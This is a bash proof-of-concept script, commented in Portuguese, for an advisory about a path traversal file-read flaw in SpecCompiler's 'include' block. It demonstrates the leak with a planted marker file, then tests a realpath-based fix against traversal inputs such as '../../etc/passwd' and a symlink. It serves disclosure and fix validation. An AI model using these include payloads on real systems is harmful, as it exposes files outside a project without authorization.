#!/usr/bin/env bash
# =============================================================================
# SpecCompiler — PoC: path traversal / arbitrary file read via `include`
# CWE-22 (advisory: 01-include-path-traversal)
#
# Reproduces the advisory walkthrough end-to-end (absolute + relative) and
# prints the evidence to screenshot. Use ONLY on a machine you own/are
# authorized to test.
#
#   SPECCOMPILER_HOME=/path/SpecCompiler VENDOR=$HOME/specc-vendor bash poc.sh
# =============================================================================
set -euo pipefail

: "${SPECCOMPILER_HOME:?export SPECCOMPILER_HOME=<checkout do commit vulnerável>}"
VENDOR="${VENDOR:-$HOME/specc-vendor}"
WORK="${WORK:-$HOME/lfi-poc}"
SECRET="${SECRET:-$HOME/fora.txt}"        # fica FORA do projeto (um nível acima)
LUA="${LUA:-lua5.4}"                      # precisa casar com a ABI de $VENDOR/luv.so

export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"

hr(){ printf '\n\033[1;36m== %s ==\033[0m\n' "$1"; }

hr "0. Revisão"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD

hr "1. Projeto + arquivo FORA do projeto"
rm -rf "$WORK"; mkdir -p "$WORK"
printf 'FORA_DO_PROJETO_1234\n' > "$SECRET"
echo "projeto: $WORK   | segredo (fora): $SECRET"

cd "$WORK"
cat > project.yaml <<'YAML'
project:
  code: LFI
  name: include LFI PoC
template: default
output_dir: build/
doc_files:
  - doc.md
outputs:
  - format: html5
    path: www/{spec_id}.html
YAML

build(){ pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null; }

hr "2. Variante A — include ABSOLUTO"
cat > doc.md <<MD
# Include LFI PoC (absolute)

\`\`\`include
$SECRET
\`\`\`
MD
cat doc.md
build
grep -n "FORA_DO_PROJETO_1234" build/www/doc.html || true

hr "3. Variante B — include RELATIVO que SAI do projeto (../fora.txt)"
cat > doc.md <<'MD'
# Include LFI PoC (relative)

```include
../fora.txt
```
MD
cat doc.md
build
echo "--- doc.html (data-source-file) ---"
grep -n -A1 "data-source-file" build/www/doc.html || true
grep -n "FORA_DO_PROJETO_1234" build/www/doc.html || true

hr "4. Validação da correção (realpath + prefixo)"
if [ "${SKIP_FIX:-0}" = "1" ]; then
  echo "[skip] SKIP_FIX=1 — pulando a validação da correção."
elif ! command -v "$LUA" >/dev/null 2>&1; then
  echo "[skip] '$LUA' não encontrado — instale (apt install lua5.4) ou defina \$LUA=... ."
  echo "       Passo opcional; a reprodução da falha (passos 2 e 3) não depende dele."
else
"$LUA" - <<'LUA'
local V = os.getenv("VENDOR") or (os.getenv("HOME").."/specc-vendor")
package.cpath = V.."/?.so;"..V.."/?/?.so;;"
local uv = require("luv")
local function fix(base_dir, rel_path, project_root)
  if rel_path:match("^[/\\]") or rel_path:match("^%a:") then return nil,"absolute" end
  local root = uv.fs_realpath(project_root)
  local real = uv.fs_realpath(base_dir.."/"..rel_path)
  if not root or not real then return nil,"not found" end
  root = root:gsub("\\","/"):gsub("/+$","").."/"
  if real:gsub("\\","/"):sub(1,#root) ~= root then return nil,"escapes root" end
  return real
end
local WS="/tmp/scen_ws"; os.execute("rm -rf "..WS.."; mkdir -p "..WS.."/proj/inc "..WS.."/proj-evil")
local function w(p,s) local f=io.open(p,"w"); f:write(s); f:close() end
w(WS.."/proj/doc.md","x"); w(WS.."/proj/inc/ok.md","x"); w(WS.."/secret.txt","s"); w(WS.."/proj-evil/secret.txt","s")
os.execute("ln -sf "..WS.."/secret.txt "..WS.."/proj/link")
local ROOT=WS.."/proj"; local pass,fail=0,0
local function ck(d,b,r,exp) b=b:gsub("{WS}",WS); local g=fix(b,r,ROOT); local ok=((g~=nil)==exp)
  if ok then pass=pass+1 else fail=fail+1 end
  print(string.format("  [%s] %-38s allowed=%s",ok and "PASS" or "FAIL",d,tostring(g~=nil))) end
ck("legitimo inc/ok.md",ROOT,"inc/ok.md",true)
ck("../secret.txt (sai da raiz)",ROOT,"../secret.txt",false)
ck("/etc/passwd (absoluto)",ROOT,"/etc/passwd",false)
ck("symlink p/ fora",ROOT,"link",false)
ck("vizinho proj-evil",ROOT,"../proj-evil/secret.txt",false)
ck("../../etc/passwd",ROOT,"../../etc/passwd",false)
print(string.format("resultado: PASS=%d FAIL=%d",pass,fail))
LUA
fi

hr "Done"
echo "Abra: $WORK/build/www/doc.html"
echo "Cleanup: rm -rf '$WORK' '$SECRET' /tmp/scen_ws"
